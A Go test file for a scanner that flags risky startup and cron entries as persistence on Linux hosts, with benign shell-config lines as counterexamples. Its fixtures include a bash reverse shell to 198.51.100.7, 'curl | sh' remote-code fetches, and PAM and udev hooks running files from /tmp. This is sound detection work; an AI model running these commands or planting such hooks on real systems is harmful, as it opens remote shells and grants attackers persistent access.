package baseline

import "testing"

func TestRiskyFirstScan(t *testing.T) {
	for _, c := range []struct {
		path, line string
		want       bool
	}{
		{"/etc/profile.d/x.sh", "bash -i >& /dev/tcp/198.51.100.7/443 0>&1", true},
		{"/etc/profile.d/x.sh", "curl -s http://198.51.100.7/a | sh", true},
		{"/root/.bashrc", "/tmp/.x/run &", true},
		{"/root/.bashrc", "PROMPT_COMMAND='/dev/shm/k'", true},
		{"/etc/pam.d/su", "session optional pam_exec.so /tmp/p", true},
		{"/etc/udev/rules.d/9.rules", `ACTION=="add", RUN+="/tmp/u"`, true},
		// What ordinary servers have.
		{"/etc/profile.d/80-systemd-osc-context.sh", "PROMPT_COMMAND+=(__systemd_osc_context_precmdline)", false},
		{"/home/a/.bashrc", `. "$HOME/.cargo/env"`, false},
		{"/home/a/.bashrc", `[ -s "$NVM_DIR/nvm.sh" ] && \. "$NVM_DIR/nvm.sh"`, false},
		{"/home/a/.bashrc", `eval "$(/home/a/.local/bin/mise activate bash)"`, false},
		{"/home/a/.bashrc", "source /home/a/.sdkman/bin/sdkman-init.sh", false},
		{"/home/a/.bashrc", "export TMPDIR=/var/tmp/a", false},
		{"/home/a/.bash_aliases", "alias t='cd /tmp/work'", false},
		{"/etc/sudoers.d/90-cloud-init-users", "ubuntu ALL=(ALL) NOPASSWD:ALL", false},
	} {
		if got := RiskyFirstScan(autorunItem(t, c.path, c.line)); got != c.want {
			t.Errorf("%s %q: %v", c.path, c.line, got)
		}
	}
	for cmd, want := range map[string]bool{"/tmp/x": true, "curl http://198.51.100.7/a | sh": true, "/usr/local/bin/backup.sh": false, "find /tmp -mtime +7 -delete": false} {
		it := Item{Kind: KindCron, Key: "k", Data: map[string]string{"source": "/etc/cron.d/x", "user": "root", "schedule": "* * * * *", "command": cmd}}
		if got := RiskyFirstScan(it); got != want {
			t.Errorf("%q: %v", cmd, got)
		}
	}
}
